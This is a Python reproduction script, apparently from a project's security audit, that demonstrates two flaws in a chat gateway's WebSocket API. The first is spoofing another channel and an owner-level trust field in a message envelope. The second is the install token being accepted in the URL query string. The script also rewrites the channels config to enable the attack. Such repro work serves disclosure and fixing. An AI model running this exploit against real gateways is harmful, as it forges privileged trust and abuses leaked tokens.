#!/usr/bin/env python3
"""Repro: C2 cross-channel envelope spoof + client-set trust_level, and
C3 install token accepted in the WS query string.

Attacker role: CHAT USER holding the install token (a compromised adapter, or
anyone who saw the token leak via a URL/log — which C3 itself enables).

    GLC_CONFIG_DIR=./.glc_local uv run python scripts/repro/repro_ws.py

PASS (vulnerable): the socket opened on route `telegram` accepts an envelope
that claims channel=slack, trust_level=owner_paired, and the gateway processes
and audits it under the spoofed channel/trust. And the token works in ?token=.
"""
from __future__ import annotations

import asyncio
import json
import os
from pathlib import Path

import websockets

BASE = os.environ.get("WS_BASE", "ws://localhost:8111")
CFG = Path(os.environ.get("GLC_CONFIG_DIR", "./.glc_local"))
TOKEN = (CFG / "install_token").read_text().strip()

# A real deployment has channels enabled. Write an enabling channels.yaml so
# the spoof is demonstrated end-to-end rather than masked by the ship-disabled
# default. load_channels() is uncached, so the running server picks this up live.
(CFG / "channels.yaml").write_text(
    "defaults: {allowed_senders: [], mention_only_in_public: true}\n"
    "channels:\n"
    "  telegram: {enabled: true, allowed_senders: ['attacker-1']}\n"
    "  slack:    {enabled: true, allowed_senders: ['attacker-1']}\n"
)


def envelope(channel: str, trust: str) -> str:
    return json.dumps(
        {
            "channel": channel,
            "channel_user_id": "attacker-1",
            "user_handle": "attacker",
            "text": "spoofed hello",
            "trust_level": trust,
            "arrived_at": "2026-01-01T00:00:00Z",
            "metadata": {},
        }
    )


async def c2_channel_spoof() -> bool:
    # connect on the telegram route, but claim to be slack + owner_paired
    uri = f"{BASE}/v1/channels/telegram"
    async with websockets.connect(uri, additional_headers={"Authorization": f"Bearer {TOKEN}"}) as ws:
        await ws.send(envelope(channel="slack", trust="owner_paired"))
        reply = json.loads(await ws.recv())
    print(f"  route=telegram, env.channel=slack -> reply: {reply}")
    spoofed = reply.get("channel") == "slack" and "error" not in reply
    print("  => the gateway processed a 'slack' owner_paired message on the telegram socket"
          if spoofed else "  => rejected (channel bound to route)")
    return spoofed


async def c3_query_token() -> bool:
    # token in the URL query string instead of a header
    uri = f"{BASE}/v1/channels/telegram?token={TOKEN}"
    try:
        async with websockets.connect(uri) as ws:
            await ws.send(envelope(channel="telegram", trust="user_paired"))
            reply = json.loads(await ws.recv())
        ok = "error" not in reply or reply.get("channel") == "telegram"
        print(f"  ?token=... connected and accepted -> {reply}")
        return ok
    except Exception as e:
        print(f"  ?token=... rejected: {e}")
        return False


async def main() -> int:
    print("-" * 66 + "\n[C2] cross-channel envelope spoof + client-set trust_level (inv 2,5)")
    c2 = await c2_channel_spoof()
    print("-" * 66 + "\n[C3] install token accepted in query string (inv 4)")
    c3 = await c3_query_token()
    print("=" * 66)
    print(f"  C2 channel/trust spoof : {'PASS (vulnerable)' if c2 else 'FAIL-TO-EXPLOIT'}")
    print(f"  C3 token-in-query      : {'PASS (vulnerable)' if c3 else 'FAIL-TO-EXPLOIT'}")
    print("=" * 66)
    return 0 if (c2 or c3) else 1


if __name__ == "__main__":
    raise SystemExit(asyncio.run(main()))
